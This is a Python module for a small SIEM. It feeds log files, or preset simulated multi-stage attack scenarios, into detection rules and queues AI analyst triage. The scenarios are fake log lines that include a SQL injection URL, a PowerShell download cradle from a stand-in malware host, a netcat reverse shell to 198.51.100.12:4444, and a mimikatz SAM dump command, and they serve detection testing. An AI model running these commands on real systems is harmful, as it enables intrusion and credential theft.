"""Security Log Feeder & Preset Attack Scenario Injector (CLI + Library for Web Ingest).
Allows feeding raw log files or curated multi-stage attack scenarios straight into the SIEM
and immediately queuing VIP Agentic AI SOC Analyst investigations.
"""
import argparse
import json
import time
from datetime import datetime

from db_utils import get_db, init_db
from detection_engine import RuleCorrelationEngine, load_rules, notify_dashboard, upsert_alert
from log_aggregator import enrich_event, load_threat_intel, parse_any_log


def build_preset_scenarios() -> dict[str, list[str]]:
    now_iso = datetime.now().isoformat()
    now_web = datetime.now().strftime("%d/%b/%Y:%H:%M:%S +0000")
    now_ssh = datetime.now().strftime("%b %d %H:%M:%S")

    return {
        "apt_killchain": [
            f'{now_web[:0]}185.190.140.22 - - [{now_web}] "GET /product.php?id=1%20union%20select%20username,password%20from%20users HTTP/1.1" 200 4120 "sqlmap/1.8.2"',
            json.dumps({
                "timestamp": now_iso,
                "host": "finance-pc",
                "event_type": "process_creation",
                "user": "SYSTEM",
                "process_name": "powershell.exe",
                "cmdline": "powershell.exe -ExecutionPolicy Bypass -enc DownloadString('http://malware-download-site.com/stage2.ps1')",
                "details": "Suspicious PowerShell cradle spawned after web exploit",
            }),
            json.dumps({
                "timestamp": now_iso,
                "host": "finance-pc",
                "event_type": "registry_change",
                "user": "admin_local",
                "process_name": "reg.exe",
                "target_path": "HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Updater",
                "action": "Created",
                "details": "Persistence pointing to C:\\windows\\temp\\nc.exe -e cmd.exe 198.51.100.12 4444",
            }),
            f"{now_iso}\t192.168.1.15\t52144\t198.51.100.12\t22\tTCP\t84500000\t2100\tALLOW",
        ],
        "ssh_bruteforce": [
            f"{now_ssh} auth-srv sshd[{21000 + i}]: Failed password for root from 185.190.140.22 port {45100 + i} ssh2"
            for i in range(6)
        ],
        "endpoint_mimikatz": [
            json.dumps({
                "timestamp": now_iso,
                "host": "workstation-admin",
                "event_type": "process_creation",
                "user": "SYSTEM",
                "process_name": "mimikatz.exe",
                "cmdline": "C:\\temp\\mimikatz.exe privilege::debug lsadump::sam exit",
                "details": "LSASS credential dump detected (sha256=9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08)",
            }),
        ],
        "portscan_c2": [
            f"{now_iso}\t203.0.113.5\t44120\t192.168.1.10\t{p}\tTCP\t0\t0\tDENY"
            for p in (21, 22, 23, 25, 110, 139, 445, 1433, 3389)
        ],
    }


def ingest_lines(lines: list[str], source_hint: str = "auto") -> dict:
    """Normalize, enrich, store, and evaluate raw security log lines immediately."""
    init_db()
    iocs = load_threat_intel()
    rules = load_rules()
    rule_engine = RuleCorrelationEngine(rules)
    now_ts = time.time()

    inserted_events: list[dict] = []
    created_alerts: list[dict] = []

    with get_db() as conn:
        for raw_line in lines:
            if not raw_line or not raw_line.strip():
                continue
            normalized = parse_any_log(raw_line, source_hint=source_hint)
            if not normalized:
                continue
            row_tuple = enrich_event(normalized, raw_line, iocs)
            cur = conn.execute(
                """
                INSERT INTO normalized_events (
                    timestamp, source, signature_id, name, severity,
                    source_ip, dest_ip, user, geoip_country,
                    threat_intel_match, raw_message, extensions
                ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
                """,
                row_tuple,
            )
            ev_id = cur.lastrowid
            ev_dict = {
                "id": ev_id,
                "timestamp": row_tuple[0],
                "source": row_tuple[1],
                "signature_id": row_tuple[2],
                "name": row_tuple[3],
                "severity": row_tuple[4],
                "source_ip": row_tuple[5],
                "dest_ip": row_tuple[6],
                "user": row_tuple[7],
                "threat_intel_match": row_tuple[9],
                "raw_message": row_tuple[10],
                "extensions": row_tuple[11],
            }
            inserted_events.append(ev_dict)

            matched = rule_engine.evaluate(ev_dict, now_ts)
            if matched:
                for rule, hit_count in matched:
                    desc = rule["description"]
                    if hit_count > 1:
                        desc = f"{desc} (Observed {hit_count} matching events in ingested batch)."
                    sev = "critical" if ev_dict["severity"] == "critical" else rule["level"]
                    aid, is_new = upsert_alert(
                        conn,
                        event_id=ev_id,
                        timestamp=ev_dict["timestamp"],
                        tier="Tier A - Rule",
                        rule_id=rule["id"],
                        title=rule["title"],
                        description=desc,
                        severity=sev,
                        source_ip=ev_dict["source_ip"],
                        user=ev_dict["user"],
                    )
                    if aid:
                        # Boost manually ingested alerts to VIP priority=150 for instant AI triage
                        conn.execute(
                            "UPDATE ai_jobs SET priority = MAX(priority, 150) WHERE alert_id = ?",
                            (aid,),
                        )
                        created_alerts.append({"id": aid, "is_new": is_new})
            elif ev_dict["severity"] in ("high", "critical") or ev_dict["threat_intel_match"] == 1:
                aid, is_new = upsert_alert(
                    conn,
                    event_id=ev_id,
                    timestamp=ev_dict["timestamp"],
                    tier="Tier A - Ingested IOC/Threat",
                    rule_id=ev_dict["signature_id"],
                    title=ev_dict["name"],
                    description=f"High-priority security log ingested manually ({ev_dict['source']}).",
                    severity=ev_dict["severity"],
                    source_ip=ev_dict["source_ip"] or ev_dict["dest_ip"],
                    user=ev_dict["user"],
                )
                if aid:
                    conn.execute(
                        "UPDATE ai_jobs SET priority = MAX(priority, 150) WHERE alert_id = ?",
                        (aid,),
                    )
                    created_alerts.append({"id": aid, "is_new": is_new})

        conn.commit()

    unique_alerts: dict[int, str] = {}
    for item in created_alerts:
        aid = item["id"]
        if aid not in unique_alerts or item["is_new"]:
            unique_alerts[aid] = "new" if item["is_new"] else "updated"

    for aid, ev_type in unique_alerts.items():
        notify_dashboard(aid, ev_type)

    return {
        "events_ingested": len(inserted_events),
        "alert_ids": list(unique_alerts.keys()),
    }


def main():
    parser = argparse.ArgumentParser(description="Feed security logs or preset attack scenarios into Mini SIEM v3.0.")
    parser.add_argument("--file", help="Path to a .log, .txt, or .json log file to ingest")
    parser.add_argument(
        "--scenario",
        choices=["apt_killchain", "ssh_bruteforce", "endpoint_mimikatz", "portscan_c2"],
        help="Inject a curated attack scenario for testing Agentic AI investigation",
    )
    parser.add_argument("--source", default="auto", choices=["auto", "web", "auth", "network", "endpoint"])
    args = parser.parse_args()

    if args.file:
        with open(args.file, "r", encoding="utf-8", errors="replace") as f:
            lines = f.readlines()
    elif args.scenario:
        lines = build_preset_scenarios()[args.scenario]
    else:
        parser.error("Specify either --file <path> or --scenario <name>")
        return

    res = ingest_lines(lines, source_hint=args.source)
    print(
        f"[Log Feeder] Ingested {res['events_ingested']} event(s) -> "
        f"Triggered/Updated Alert IDs: {res['alert_ids'] or 'None (benign telemetry)'}"
    )


if __name__ == "__main__":
    main()
